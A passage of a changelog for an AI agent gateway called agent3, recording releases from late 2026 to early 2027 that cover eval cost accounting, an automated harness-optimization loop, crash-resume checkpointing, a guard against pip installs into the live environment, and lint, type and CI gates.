  summary all keep it, and the optimize printout shows the hit share for both sides.
- **One 3-task hidden sweep, billed two ways** (3/3 all-pass, executor calls 72 → 32:
  cron-next 31→13, inventory-bugs 18→10, ratelimit-state 23→9): executor input **95%**
  cache-hit, proposer **92%**. Executor ¥3.7961 → **¥0.9718**, proposer ¥7.2639 → **¥1.9352**,
  total ¥11.0601 → **¥2.9070**. So "the proposer is 4.2× the executor" was a list-price
  artifact: the real ratio is ~2×, and a 3-task sweep costs about ¥3 — which makes repeated
  sampling for variance affordable. Report: `evals/results/optimize-hidden-cache-20270101.json`.
- **Executor token totals now come from the per-call spans**, not from
  `substrate.last_usage`: compaction trims the message list that `last_usage` is summed from,
  and one rollout reported 252,770 input tokens where its spans saw 803,841 (the printed
  cache-hit share came out at 108%). `_sum_execution_tokens` sums `meta.json` — the same source
  as `cost_cny` — so tokens, cost and hit share agree.
- **Three repeats of the same config, cache-aware billing** (3 hidden tasks, k=1 parallel):
  3/3 all-pass every time; executor calls 72→32, 84→39, 102→50 (chosen is lower in **all 9**
  base→chosen pairs); spend ¥2.9070 / ¥2.6406 / ¥3.4663, mean **¥3.00** per sweep. Run-to-run
  spread of the *base* run alone is as wide as the effect (ratelimit-state base 23 / 27 / 46
  calls), so small proposer edits still need repeats. Report:
  `evals/results/optimize-hidden-cache-repeats-20270101.json`.
- Caveat, deliberately not fixed here: the live session ledger (`/cost`, ops summary,
  `turn_engine._usage`) still bills at list price — it aggregates prompt/completion tokens only
  and has no cache_read field yet. Only the optimize/eval path is cache-aware.
- Tests: cache hit / miss / clamp arithmetic, a middleware span that records 900/1000 cached
  tokens and bills ¥0.0002 instead of ¥0.001, proposer cache-read accumulation, trace and
  adapter totals, span-derived executor totals. 753 passed, ruff + basedpyright clean.


## 0.74.8 (2027-01-01)

The hidden tier is swept, the hard tier is swept, and the proposer's evidence tree no longer
carries the same trajectory twice.

- **Reflection pool stops repeating candidate trajectories** (harness2 fork patch). The
  post-adoption `experience` session gets every candidate's trajectory in `context/rollouts/`
  and got each one *again* as `context/pool/<label>/rollout.md`; the pool now carries only its
  harness and the diff against the chosen tree, and `ContextTree.layout` says where the
  trajectories live. Measured on disk: the reflection pool goes 300K → 196K chars for one
  hidden task, and no `pool/*/rollout.md` is written any more.
- **The hard tier (6 tasks) is swept**: 6/6 all-pass, executor model calls 74 → **52** (-30%)
  — dst-business-hours 12→6, dual-machine-schedule 14→9, hard-ledger-audit 8→**13**,
  long-context-supersession 8→8, multi-bug-suite 22→10, stateful-inventory-replay 10→6.
  Executor ¥2.8666 + proposer ¥12.0374 = ¥14.9040. Report:
  `evals/results/optimize-hard-20270101.json`.
- **Across the 13 base→chosen pairs measured on the hidden and hard tiers: executor model
  calls 205 → 124 (-40%)**, every task still all-pass; 11 pairs improve, 1 is equal, 1 is
  worse (hard-ledger-audit 8→13, all criteria still passed).
- **Single-sample A/B is not enough to see a proposer saving.** The 3-task hidden sweep was
  repeated after the pool fix: still 3/3 all-pass, but spend went *up* (executor ¥2.61 →
  ¥4.02, proposer ¥6.85 → ¥11.66) and the propose sessions — which the change cannot touch —
  ran 30–50% more prompt tokens per call. So the run-to-run spread on this loop is larger than
  the edit's effect; the repeat is recorded as-is in
  `evals/results/optimize-hidden-dedup-20270101.json` and no saving is claimed.
- Test: `tests/test_evals_adapter.py` asserts a pool entry without a rollout writes no
  `rollout.md`, still writes `harness.diff`, and that the layout points at `context/rollouts/`.
  820 passed, ruff + basedpyright clean.


## 0.74.7 (2027-01-01)

The proposer's own bill was 70% of an optimize run; the sweep over the hidden tier now runs
with a lean proposer and per-session accounting.

- **Lean proposer rules** in `_PROPOSER_SYSTEM`: locate with grep before reading (never read
  the same file twice), batch independent tool calls into one turn, the harness is text --
  no pytest / ruff / git, at most one `execute` syntax check, write only under
  `context/harness/`, stop as soon as the edits are in. Same task
  (`hidden-duration-parse`) before → after: proposer ¥3.8307 → **¥1.3017**, 3.55M → **1.11M**
  prompt tokens (-69%), 4 sessions / 55 llm calls (max 18). Total ¥5.4347 → **¥2.2880**.
  Report: `evals/results/optimize-hidden-duration-parse-lean-20270101.json`.
- **Per-session proposer accounting** (`LlmProposer.session_log`): each session records
  `llm_calls`, prompt / completion tokens, cost, wall time, the graph error that cut it off
  and the mission's first line. Written into `optimize.json` (`proposer_sessions`) and
  printed as one summary line, so the next cost cut has a target.
- **A 40-step proposer budget is too tight** — tried as the default, it hit
  `GraphRecursionError` in 2 of 8 sessions on the bigger hidden tasks (the compose session for
  `hidden-cron-next`, and an experience session, at ¥1.8 wasted). Default stays 80.
- **Stage-3 sweep on the hidden tier** (`--tier hidden`, k=1 parallel, deepseek-flash,
  executor recursion_limit 64, shared library): **5/5 tasks all-pass**, the adopted harness
  halves the executor's model calls every time — duration-parse 18→14, cron-next 23→10,
  inventory-bugs 16→9, ratelimit-state 14→7, change-request kept base (27/27 either way).
  Executor ¥2.61 + proposer ¥6.85 for the last three tasks (¥9.47); proposer is ¥2.28 per
  task and still the largest line. Reports:
  `evals/results/optimize-hidden-rest-lean-20270101.json`.
- Tests: 819 passed, ruff + basedpyright clean.


## 0.74.6 (2027-01-01)

The Harness² closed loop now runs on the auto-graded eval set: `agent3 optimize`.

- **`agent3 optimize`** — stage-3: base rollout → propose → edit → execute → select per task
  → judge what selection adopted. Driven by harness2's `run_domain` recursion over
  `Agent3EvalAdapter` (hermetic file-tool surface), with the in-process `LlmProposer` on both
  the proposer and the selector channel, and harness2's `judge` + `report` for the score.
  `optimize.json` reports per task: base vs chosen grade, `llm_calls` / `tool_calls` /
  `prompt_tokens` / `cost_cny` / `budget_stop`, the harness diff (added / removed / modified /
  `always_on_char_delta`) and the proposer's own `<notes>` reason.
- **First real-model closed-loop datapoint** (`hidden-duration-parse`, k=1 parallel,
  deepseek-flash): base 9/9 in 31 model calls (¥0.5379, step budget exhausted) → adopted
  final 9/9 in **20 model calls** (¥0.3675). The optimizer wrote a `deliverable-check` skill +
  `scripts/check_deliverables.py` and filled the empty `guardrails.md` /
  `tool_guidance.md` from concrete moments in the base trajectory (the run never wrote
  `answer.txt`, and hit five sandbox rejections it then invented expectations around).
  Report: `evals/results/optimize-hidden-duration-parse-20270101.json`.
  Spend: executor ¥1.6040 + proposer ¥3.8307 = **¥5.4347** — 70% of it is the proposer's own
  3.55M prompt tokens, which is now the cost bottleneck of the loop.
- **A proposer session cut off by the step budget keeps its reply.** `LlmProposer` used
  `agent.invoke`; it now streams (`_stream_messages`), so a `GraphRecursionError` still
  returns the final text and the token usage instead of an "empty reply".
- **`deliverable_files` reports what the rollout produced**, not what it was handed: files
  staged into the workspace (harness tree, task material) whose bytes are unchanged are
  skipped, so the proposer's `context/deliverables/` is the answer and the edits, not a dozen
  copies of its own harness. `execute` records the staged hashes in `meta.json` (`initial`).
- `Agent3EvalAdapter.validate_tree` parameter renamed to match the `BenchmarkAdapter`
  protocol (basedpyright could not assign the adapter to the protocol before).

## 0.74.5 (2027-01-01)

Eval harnesses can now be compared on the efficiency axis, and a lean harness wins big.

- **First measurable headroom.** On the 5-task `hidden` tier with deepseek-flash, the stock
  eval base harness scores 5/5 (64/64 criteria) in 144 model calls / 178 tool calls /
  2.37M prompt tokens / ¥2.67 / 313 s, with 3 of 5 runs cut off by the step budget.
  `evals/harnesses/lean` — the *same* four always-on files rewritten to say "batch the
  reads, write once, verify once, don't tour the harness scaffolding" — scores 5/5 (64/64)
  in **39 calls / 52 tools / 425k prompt tokens / ¥0.55 / 105 s**, 0 runs cut off
  (repeat run: 46 calls, ¥0.64 → −73% calls, −79% cost, −82% prompt tokens, −66% wall).
  Report: `evals/results/eval-hidden-efficiency-20270101.json`.
- **A budget-stopped rollout no longer loses its trajectory.** `DeepAgentsSubstrate.run_agent`
  called `agent.invoke`, so `GraphRecursionError` threw away every message produced: the
  rollout's `trajectory.md` was 1 byte, `meta.usage` was `{}` and eval totals showed 0
  tokens. It now streams (`stream_mode="values"`), keeps the last state on a graph error and
  records the error in `last_error`; the eval adapter writes `error` plus `prompt_tokens` /
  `completion_tokens` / `cost_cny` / `harness` into `meta.json`.
- **Hermetic eval runs were still handing out network tools**: `HERMETIC_TOOLS` missing
  `stt` / `video` left `transcribe_audio` / `generate_video` on the eval surface (19 → 17
  tools, 3519 → 2976 char system prompt), contradicting the "no web / no A2A / no MCP"
  comment. Test asserts every network family is off.
- `agent3 eval` gains `--tier` (e.g. `--tier hidden`), `--harness <dir>` (run a refined
  harness tree), `--tag` (arm label), `--recursion-limit`, per-row `llm_calls` / `tool_calls`
  / `prompt_tokens` / `cost_cny` / `stopped_at_budget`, and a `totals` block in `eval.json`.

## 0.74.4 (2026-12-31)

Outage guard: a pip install can no longer delete the gateway's own console script.

- **Incident (23:43–23:55).** An `pip install -e . --prefix /tmp/...` run with the gateway's
  own interpreter (`/data/envs/agent3/bin/python`) made pip uninstall the existing `agent3`
  0.28.2 editable distribution first — removing `<venv>/bin/agent3` — and put the new files
  under `--prefix`. The live process kept running; the queued restart at 23:43:56 then hit
  systemd `status=203/EXEC` and looped 132 → 137 restarts for 12 minutes until the env was
  reinstalled by hand.
- `self/plugin/env_guard.py` (bundled harness plugin, hot-reloaded, applies to every session):
  a `PreToolUse` hook that blocks `execute` commands whose `pip install`/`pip uninstall`
  targets the running env (bare `pip`/`python -m pip` resolved through the gateway's PATH,
  an interpreter under the env's `bin/`, or `--prefix`/`--target` pointing at the env).
  `AGENT3_ALLOW_ENV_MUTATION=1` lets a deliberate repair through.
- `agent3 doctor`: new `entrypoint` check — fails with the `203/EXEC` warning when
  `<venv>/bin/agent3` is missing. `version` no longer warns about a lagging dist-info when the
  install is editable (the source is live; refreshing metadata would mean pip against the live env).
- Tests: `tests/test_env_guard_plugin.py` (4) + doctor entrypoint check; `test_status_cli` no
  longer flips `today_turns` when the suite runs across local midnight.

## 0.74.3 (2026-12-31)

CI green again: `basedpyright` resolves the vendored `harness2`.

- **CI has failed on the type check since v0.73.2.** CI installs the package editable;
  setuptools then maps the vendored `harness2` through a meta-path finder
  (`__editable___agent3_*_finder`), which the type checker cannot follow, so every
  `from harness2…` import was a `reportMissingImports` failure. Locally the check passed
  only because the dev shell exports `PYTHONPATH=third_party/harness2` — CI does not.
- `[tool.basedpyright] extraPaths = ["third_party/harness2"]` makes the check resolve the
  source tree without any environment variable (`env -u PYTHONPATH basedpyright` → 0 errors;
  covered `tests` step: 806 passed, coverage 90.5% ≥ 90 gate).
- No runtime change: an editable install already maps `harness2`, and the wheel ships it.

## 0.74.2 (2026-12-31)

Fix the legacy-workspace adoption pass (v0.74.1) and backfill every live workspace.

- **Adoption stopped after the first stale file.** `_sync_tree` flipped its `has_seed` flag
  inside the loop, so on a pre-0.74.1 workspace only the first differing file was adopted and
  the rest were marked `<edited>` (the live QQ workspace ended up with a stale
  `systemprompt.md` while its skills were updated). The flag is now computed once per call;
  a legacy workspace adopts *all* stale seed files in one pass, each previous copy under
  `.agent3/seed_backup/`.
- Test extended to a legacy workspace with two stale files plus a post-adoption edit.
- All 16 live workspaces re-synced; `agent3 prompt-check` passes on every one.

## 0.74.1 (2026-12-31)

Session workspaces now follow `self/` updates for files the agent never touched.

- **Seed manifest + upstream sync.** `TurnEngine.workspace_for` kept its one-shot seed: an
  existing session workspace only gained *missing* files, so a `systemprompt.md` or skill
  that changed in `self/` (e.g. the new `## Restarting the gateway` section, trimmed skill
  descriptions) never reached a session created earlier. `_sync_tree` now writes a hash
  manifest to `<workspace>/.agent3/seed.json` and, on every access, upgrades a file whose
  content still equals its seed to the new `self/` version; a file whose hash moved was
  edited in the session workspace and is marked `<edited>` (never overwritten again). A
  legacy workspace without a manifest adopts the upstream file once, saving the previous
  copy under `.agent3/seed_backup/`.
- Tests: `tests/test_turn_engine_extra.py` (`test_workspace_follows_upstream_unless_edited`,
  `test_legacy_workspace_is_adopted_with_backup`); existing "agent edits are preserved"
  assertions still hold. 806 passed, ruff (src/tests) and basedpyright 0.

## 0.74.0 (2026-12-31)

Prompt regression gate (zero cost) — plus the shadow-skill bug it immediately caught.

- **`agent3 prompt-check [PATH…] [--json]`** (`core/prompt_check.py`, `cli/promptcheck.py`):
  a deterministic gate on the harness prompt and the skills it advertises. For a harness
  tree it asserts the sections and hard-rule clauses the prompt must keep (`## Your
  harness`, `## Your own source code`, `## Restarting the gateway (never from the shell)`,
  `write_file`, `request_restart`, `systemctl restart agent3-gateway`) both in
  `systemprompt.md` and in the assembled `build_system_prompt()`; for a skills container it
  checks the table hygiene: frontmatter parses, `name` == directory, `description` <= 60
  chars (the length the self-review writes, one line per skill), duplicate names, a
  `skills/skills/` shadow library, and `SKILL.md` files below the first level. Default
  targets: `self/` + the user library. Exit 1 on any error; `tests/test_prompt_check.py`
  (6) runs it in CI.
- **Fix — self-review wrote shadow copies of every skill into the user library.**
  `apply_actions` was handed `extra_roots=[user_skills_dir()]` (`~/.agent3/skills`) but
  `_skill_path` appended another `skills/`, so created/patched skills landed in
  `~/.agent3/skills/skills/<name>/SKILL.md`. `TurnEngine._overlay_skills` mirrors the
  library with `rglob`, so every session workspace got `skills/skills/<name>/SKILL.md`
  too — the same skill name twice in the skills table, the stale copy sitting next to the
  live one. `_skills_base(root, tree=…)` now resolves a tree (`root/skills`) vs a skills
  container (`root`), the workspace is always treated as a tree, and a `skills/skills`
  base is refused outright. Live library + the affected workspace were cleaned up (the
  shadow copy was byte-identical to the real one before deletion).
- **Skills table trimmed**: four seeded descriptions were 84–124 chars; they are now
  <= 60 (`cognition-planning`, `self-modify`, `staged-workflow`, `working-memory`), in
  `self/skills/` and in the live session workspace.

## 0.73.7 (2026-12-31)

Reliability + observability: turns resume across a crash, and the on-disk logs export
to any OTLP collector with an aggregated dashboard.

- **Cross-process turn resume.** `infra/checkpoint.py` (`FileCheckpointSaver`, a
  langgraph `InMemorySaver` mirrored to `<session>/graph_state.pkl`) is attached to the
  deepagents graph (`DeepAgentsSubstrate.checkpoint_path`); every dispatch binds a
  per-turn thread id (`<session>#<turn>`) via `TurnEngine._begin_turn`. A turn that dies
  mid-flight (`kill -9` / OOM / host restart) leaves its completed super-steps on disk:
  the next boot's `recover_interrupted()` reports it as `resumable`, and the gateway
  runs `resume_turn` (`agent.invoke(None, config)`) instead of only apologising — the
  completed model/tool steps are **not** re-executed. `AGENT3_TURN_CHECKPOINT=0` turns it
  off; a turn that dies twice is not resumed again (`MAX_RESUME_ATTEMPTS`); the state
  file is dropped once the turn reaches a final state. The graph is invoked with
  `durability="sync"` (`TurnEngine._invoke_kwargs`): langgraph's default `async`
  durability still has the last super-step's write in a background thread when the
  process is killed, which made the resumed turn re-run a tool whose side effect had
  already happened — verified with an `os._exit(9)` child in
  `tests/test_turn_resume.py::test_hard_kill_after_tool_does_not_rerun_side_effect`.
- **OTLP export** (`infra/otel.py`, `agent3 otel export|status`): ledger rows become
  `turn` spans, `trace.jsonl` rows become `llm`/`tool` spans parented to them (OTLP/JSON
  over urllib — no SDK dependency). Deterministic span ids so a re-export deduplicates.
  Endpoint from `OTEL_EXPORTER_OTLP_TRACES_ENDPOINT` / `OTEL_EXPORTER_OTLP_ENDPOINT` /
  `AGENT3_OTEL_ENDPOINT`, headers from `OTEL_EXPORTER_OTLP_HEADERS`; `AGENT3_OTEL_EXPORT=1`
  exports each finished turn in the background.
- **Metrics dashboard** (`infra/metrics.py`, `agent3 metrics`): one roll-up across every
  output dir — turns/errors/error rate, cost + tokens, turn latency p50/p95/max, LLM call
  latency, per-model and per-day buckets, top tools by calls and time, and the lifecycle
  events (`turn_timeout`, `turn_aborted`, `turn_resume`, `fallback`, `hook`, …).
- **Resume clears its marker.** `TurnEngine._resume_turn_locked` now drops `inflight.json`
  in its `finally` (the gateway wrapper already did): a caller that resumes through the
  engine directly (CLI / TUI / A2A) no longer leaves the marker behind, which the next
  boot would have read as a fresh crash and turned into a bogus "interrupted" row.
- **Real crash-resume run (isolated gateway, `kill -9`)**: a 5-step `execute` turn was
  killed with `kill -9` while step 4 was running; the restarted process logged
  `resumable interrupted turn` → `resuming interrupted turn` → `resumed 1 interrupted
  turn(s) from the graph checkpoint`, finished steps 4–5, wrote the transcript row and
  `turn_resume`/`turn` obs events, and removed `inflight.json` + `graph_state.pkl`.
  Completed steps were not repeated; the step that was in flight when the process died ran
  again (at-least-once for that one step, exactly-once for everything before it) — the
  documented guarantee.
- **Production crash-resume run (systemd unit, 2026-12-31 22:53)**: a cron turn running
  `execute sleep 150` was killed with `kill -9` on the packaging PID mid-sleep;
  `Restart=on-failure` brought the unit back (`NRestarts=1`). The new process logged
  `resumable interrupted turn … turn=29` → `resuming interrupted turn` → `resumed 1
  interrupted turn(s) from the graph checkpoint`, re-ran only the in-flight `sleep`
  (`turn elapsed_s=153.71 tool_calls=1`), wrote exactly one transcript row and cleared
  `inflight.json` + `graph_state.pkl`.
- `tests/test_turn_resume.py` (8) + `tests/test_observability.py` (7): the end-to-end test
  drives the *default* substrate (`substrate_for` builds the deep agent itself), calls the
  real `execute` tool, dies on `os._exit(9)` and resumes in a second process — side effect
  exactly once.

## 0.73.6 (2026-12-31)

Retired the last four ruff PLR0913 waivers: the wide constructors/factories now take
a typed config dataclass plus ``**overrides``.

- `infra.config.coerce_config(cls, config, overrides, owner)` merges a dataclass
  config with keyword overrides and raises `TypeError` on an unknown name.
- New config dataclasses: `TurnEngineConfig` (core/turn_engine), `ProcessorConfig`
  (channels/gateway), `WebServeConfig` (channels/web), `ManifestFields`
  (infra/ledger). `TurnEngine`, `Agent3Processor`, `serve_web` and `build_manifest`
  keep accepting the old keyword arguments unchanged.
- `src/` now has no `PLR0911/0912/0913/0915` waivers left; `TECH_DEBT.md` empty of
  open items. `tests/test_config_coercion.py` (5 tests) covers config objects,
  override precedence and unknown-keyword rejection.

## 0.73.5 (2026-12-31)

Turn watchdog aligned with Hermes: inactivity clock + idle warning.

- `AGENT3_TURN_TIMEOUT_SECONDS` is now an **inactivity** deadline (Hermes'
  `agent.gateway_timeout`, default 1800): `TurnProgress` keeps `_last_activity`,
  reset at every model/tool boundary, so a long turn that keeps making progress is
  no longer killed at 30 minutes of wall clock. Only a turn idle past the deadline
  trips `TurnTimeout`.
- New `AGENT3_TURN_TIMEOUT_WARNING_SECONDS` (default 900, 0 off; Hermes'
  `agent.gateway_timeout_warning`): the gateway heartbeat loop pushes one
  notify-only `⏳ 本回合已经 N 分钟没有进展（最后一步：…）——仍在运行，/stop 可以中止。`
  message per turn (`TurnEngine.take_progress_warning`, `format_idle_warning`).
- Timeout notice now says "已经 N 分钟没有任何进展（最后一步：…）" and the
  `turn_timeout` obs event records the idle seconds.
- `delegate_task` children: recursion limit is no longer hard-coded to 32 ticks
  (`AGENT3_DELEGATE_RECURSION_LIMIT`, default 200 — 32 made any research-style
  child hit `GraphRecursionError`), and child token usage is folded into the parent
  turn's usage/ledger via `DeepAgentsSubstrate.usage_sink`.
- Docs site: `docs/` (11 pages) + `mkdocs.yml` (material, strict) +
  `.github/workflows/docs.yml` (build + gh-pages deploy) + `tests/test_docs.py`
  (nav ↔ files parity, relative-link check).

## 0.73.2 (2026-12-31)

Background threads report to the session's obs log again.

- `_background_review` and the memory-autosave thread run outside the turn's
  context, so `obs.record` silently dropped their events (`self_review` and
  `memory_autosave` never reached `events.jsonl`). Both now bind the session dir
  explicitly and reset it when done; `tests/test_turn_engine_extra.py` asserts the
  autosave event lands.

## 0.73.1 (2026-12-31)

Live-verification fixes for the coding feedback chain (QQ turn on v0.73.0).

- `shell_lint_file` no longer reports linter success lines as issues: ruff's
  "All checks passed!" (and `ruby -c`'s "Syntax OK") were appended to every clean
  Python write as `[agent3 shell lint] … reported issues: All checks passed!`.
- `patch_text` fuzzy strategies now keep the trailing newline: a fuzzy-indent patch of
  the last block used to glue the following line onto the replacement (file lost its
  final `\n`, ruff W292).
- LSP diagnostics default to severity ERROR only (`AGENT3_LSP_WARNINGS=1` brings
  WARN back): basedpyright strict mode buried real errors under a dozen WARN lines on
  every write.
- `tests/test_tool_search.py` isolates the process registry (`AGENT3_PROCESS_FILE`) —
  process_list picked up the host's real `~/.agent3/processes.json` and the "no
  processes started yet" assertion broke as soon as the machine had run a gateway.

## 0.73.0 (2026-12-31)

Self-improvement review notices arrive as their own chat message (Hermes parity).

- The IM gateway no longer appends the review notice to the reply text
  (`answer = answer + "\n\n💾 …"`). `TurnEngine.add_notice_sink(sink)` registers an
  out-of-band delivery path; when a sink is attached (the gateway registers one at
  startup) the review runs in a background thread after the turn — the reply is not
  delayed — and `_dispatch_notice` hands the notice to the sinks once it finishes
  (no sink: `take_notices(key)` returns it later). Without a sink (CLI/TUI/A2A/web)
  the old inline behaviour is unchanged; `run_turn(..., inline_notices=True/False)`
  overrides either way.
- Gateway: the notice is pushed with `channel.push_text` as a separate message and
  is held behind a per-session reply gate (`_reply_gates`) until the turn's reply
  event has been yielded, so the ordering is reply → review notice. Falls back to
  logging when the chat destination is unknown. Background reviews still audit to
  `self_review.jsonl`, record obs/trace spans, and add their tokens to the session
  usage after the fact.
- Tests: background review via sink, via `take_notices`, failure isolation, and a
  gateway end-to-end check that the notice leaves as its own push after the reply.

## 0.72.0 (2026-12-31)

Engineering gates: type check, full lint set, dependency lock, release pipeline.

- Types: `[tool.basedpyright]` (standard mode, Python 3.13, `include = ["src"]`),
  **0 errors / 0 warnings** over 105 files (was 269). Fixed real defects found on the
  way: `tools/processes.py` factory closures shadowed the module-level
  `process_*` implementations (calls raised `UnboundLocalError`), `Image.LANCZOS`
  removed in Pillow 13, str/dict mixups in `tools/cognition.py`, unbound locals in
  `turn_engine`, secret-string typing in `core/providers.py`, `security.py` tool
  output scrubbing now copies a `ToolMessage` instead of mutating it.
- Lint: ruff select widened to `E/W/B/C4/UP/SIM/PERF/RUF/S/PL` with pylint budgets
  (max-args 12, branches 25, returns 20, statements 100); 1500+ findings cleared
  (loop-var rebinding, manual list building, bare `subprocess.run`, `sha1(...,
  usedforsecurity=False)`, explicit `check=False`); remaining oversized functions and
  wide keyword-only signatures are `# noqa`'d with reasons and logged in
  `TECH_DEBT.md`. `ruff format` clean over 205 files.
- Lock: `requirements.lock.txt` regenerated by `scripts/update-lock.sh` (137 pins,
  third-party only) and guarded by `tests/test_lockfile.py` (well-formed/unique pins,
  every pyproject core+extra requirement present and satisfied, header version matches).
- CI: `ruff format --check`, `basedpyright`, and `agent3 security scan
  --requirements requirements.lock.txt --fail-on high` added to the test job; new
  `.github/workflows/release.yml` builds sdist+wheel on `v*` tags, checks tag ==
  pyproject == `__version__`, installs the wheel in a clean venv (asserts the
  vendored `harness2` imports and `DEFAULT_SELF_DIR` resolves), writes
  `SHA256SUMS.txt` and publishes the GitHub Release.
- Packaging: the wheel now ships the vendored `harness2` package (was repo-only, so
  `import agent3.core.substrate` failed after a wheel install) and the default
  harness `self/` as data-files under `<prefix>/share/agent3/self`;
  `config._default_self_dir()` resolves `$AGENT3_SELF_DIR` > repo `self/` > installed
  copy. Verified in a throwaway venv: skills + system prompt present after install.

## 0.71.0 (2026-12-31)

Closing Hermes-replacement gaps 2/3/4/9.

- Browser: persistent login state via Playwright `storage_state.json` under
  `~/.agent3/browser_profile` (env AGENT3_BROWSER_PROFILE; AGENT3_BROWSER_EPHEMERAL=1
  disables). Saved on close (0600, dir 0700), loaded on start; verified with a real
  Chromium cookie persistence test.
- Inbound media: `save_inbound_attachments` saves image/audio/file/video parts under
  `<session>/images|audio|files/` (50MB cap, de-dupe, safe extension); gateway injects
  notes telling the agent to call vision_analyze / transcribe_audio / read_file. Voice
  messages no longer dropped for lacking text.
- Memory: `TurnEngine._autosave_memory` retains turn summaries in Hindsight in a
  background thread; gateway defaults auto-save on when `--memory-bank` is given
  (disable with `--no-save-memory`). New `memory_reflect` + `memory_list` tools and
  updated MEMORY_NOTE.
- Profiles & upgrade: `agent3 profile list|current|show|create|use` isolates
  skills/cron/tokens/sessions under `~/.agent3/profiles/<name>`; `agent3 upgrade
  check|apply` reports behind commits and fast-forwards only when clean/ff-able.
- Tests: browser +2 (4 total incl. real Chromium cookie persistence), media inbound +3,
  memory +2 (list + autosave), profile/upgrade +4; root suite 756.

## 0.70.0 (2026-12-31)

Coding: LSP diagnostics layer (dependency-free stdio client).

- New `core/lsp_client.py`: Content-Length JSON-RPC client over stdio; initialize/
  didOpen/didChange, push `publishDiagnostics` and pull `textDocument/diagnostic`,
  server-request replies, per workspace+command session cache, request/init timeouts,
  silent degrade on missing server or error; never raises into the turn.
- Auto-detected servers on PATH: basedpyright/pyright-langserver/pylsp (.py), gopls,
  typescript-language-server, rust-analyzer, clangd; override AGENT3_LSP_SERVER.
- Middleware appends up to 15 `[agent3 lsp]` diagnostics after shell lint;
  AGENT3_LSP=off disables, AGENT3_LSP_TIMEOUT default 4s, INIT_TIMEOUT 5s.
- Optional extra `lsp = ["basedpyright>=1.40"]` (installed locally; real check returned
  `ERROR Type "Literal['not an int']" is not assignable ... [reportAssignmentType]`).
- Tests: tests/test_lsp_client.py (8); root suite expected 745.

## 0.69.0 (2026-12-31)

Coding: external shell linter feedback after writes.

- `coding_assist.shell_lint_file`: ruff (`.py`; PATH or `python -m ruff`),
  `go vet ./...` (nearest go.mod), eslint on PATH (`.js/.ts`), shellcheck (`.sh`),
  `ruby -c`, `cargo check` (nearest Cargo.toml). PATH binaries only; never project-local
  binaries. 15-line cap, default 10s timeout (AGENT3_SHELL_LINT_TIMEOUT, cap 60s),
  disabled by AGENT3_SHELL_LINT=off; timeout reported.
- Middleware runs it only when in-process syntax lint passed and appends
  `[agent3 shell lint] …` to the tool result (obs event code_shell_lint).
- Tests: tests/test_coding_assist.py (7); root suite expected 737.

## 0.68.0 (2026-12-31)

Coding capability P2: terminal/process interactivity (PTY, stdin, wait/exit code).

- `process_start(command, name="", cwd="", pty=False)`: optional cwd and PTY
  (`pty.openpty` + pump thread writing master output to the log file); non-PTY uses
  stdin=PIPE.
- New `process_send(pid, text, newline=True)` (PTY master `\r` or stdin pipe) and
  `process_wait(pid, timeout=10)` returning exit code (falls back to liveness polling
  with unknown code after a gateway restart; timeout capped at 60s).
- `process_kill` tries `killpg(pid)` then `kill(pid)`.
- Process tool list is now start/list/output/send/wait/kill; tests in
  `tests/test_processes.py` (6); root suite expected 734.

## 0.67.0 (2026-12-31)

Coding capability P1: `delegate_task` batch/parallel delegation + output_schema.

- New `core/delegate.py` + tool `delegate_task(tasks=[...] | goal=...)`: up to 5 tasks,
  parallel ThreadPoolExecutor (default concurrency 3, env AGENT3_DELEGATE_MAX_CONCURRENT,
  cap 4), results in input order; isolated child context, shared workspace/policy; nesting
  capped by AGENT3_DELEGATE_MAX_DEPTH (default 2).
- `output_schema` (JSON Schema): child instructed to answer JSON only; tool extracts and
  validates (jsonschema if available, built-in subset validator fallback); failures marked
  `(failed)` without aborting other tasks.
- Substrate wires the tool (when subagents enabled) and adds Delegation prompt note.
- Tests: `tests/test_delegate.py` 4; root suite expected 732.
- Known limitation: child model tokens are not yet counted in the parent turn usage.

## 0.66.0 (2026-12-31)

Coding context injection (Hermes-like prompt posture).

- `core/coding_context.py`: detects code workspaces (project markers, AGENTS.md /
  CLAUDE.md / .cursorrules, git repo with code); loads root instruction files
  (6k/file, 12k total); infers package manager from lockfiles; extracts verify commands
  (package.json scripts, Makefile targets, pytest/ruff/go test/cargo test); git status
  (bounded 2.5s).
- Rendered as `## Coding workspace context` and appended to the system prompt via
  `build_system_prompt(coding_context=...)`; substrate flag `coding_context=True`.
- Tests: `tests/test_coding_context.py` 4; root suite expected 728.

## 0.65.0 (2026-12-31)

Coding assist P0: post-write lint, read tracking / stale-write guard, fuzzy patch.

- `core/coding_assist.py`: middleware that syntax-lints `.py/.json/.yaml/.toml` after
  `write_file`/`edit_file`/`patch` and appends errors to the tool result; tracks
  `read_file` snapshots (mtime+size); blocks edit/patch of existing files not read in the
  session and writes after external modification (stale guard). Env: `AGENT3_CODE_GUARDS=off`,
  `AGENT3_CODE_LINT=off`.
- `tools/patch.py`: fuzzy `patch(file_path, old_string, new_string, replace_all=False)` tool
  (exact → trailing-whitespace → indentation matching), atomic write preserving mode;
  registered in security FILE_TOOLS and execute_code RPC allowlist.
- Substrate enables `coding_assist` by default and adds the patch tool.
- Tests: `tests/test_coding_assist.py` 4; root suite expected 724.

## 0.64.1 (2026-12-31)

Conversation SQLite store: one central DB per runs directory (like Hermes `state.db`).

- `infra/convdb.py` now writes `<runs>/conversations.db` (one file for all sessions)
  instead of per-session `messages.db`; tables `sessions`, `turns` (with `session`),
  `turns_fts`, `message_batches`, `archives`; indexes on session.
- `reindex_session` upserts per-session rows into the central DB; search/stats/reindex
  filter by session. Old per-session DBs can be deleted (JSONL remains authoritative).

## 0.64.0 (2026-12-31)

Conversation persistence: SQLite mirror alongside JSONL.

- New `infra/convdb.py`: per-session `messages.db` (SQLite WAL, 0600) with `turns`
  (transcript rows) + `turns_fts` FTS5 trigram index + `message_batches` + `archives`;
  best-effort mirror (DB failure logs a warning, never blocks JSONL writes).
- `store.append_transcript/append_messages/rewrite_messages/archive_messages` dual-write;
  `load_messages` falls back to the SQLite mirror when JSONL is absent/empty.
- `session_search` prefers `messages.db` (falls back to JSONL scan when no DB).
- CLI: `agent3 sessions reindex [--force]`, `agent3 sessions search <query> [--limit N]`,
  `agent3 sessions stats`.
- Tests: `tests/test_convdb.py` 4; root suite expected 720.

## 0.63.0 (2026-12-31)

P1 reopen batch 3 (final): `/suggestions`, `/reasoning`, `/fast`, `/rollback`, `/moa`.

- `/suggestions` (`/建议`): catalog/pending/accept/dismiss/clear; `accept` creates a cron job
  via the gateway cron store; store `workspace/.agent3/suggestions.json` (0600).
- `/reasoning [level|off|status]`: per-session `reasoning.txt`; passes `reasoning_effort` via
  provider extra_body (requires upstream support).
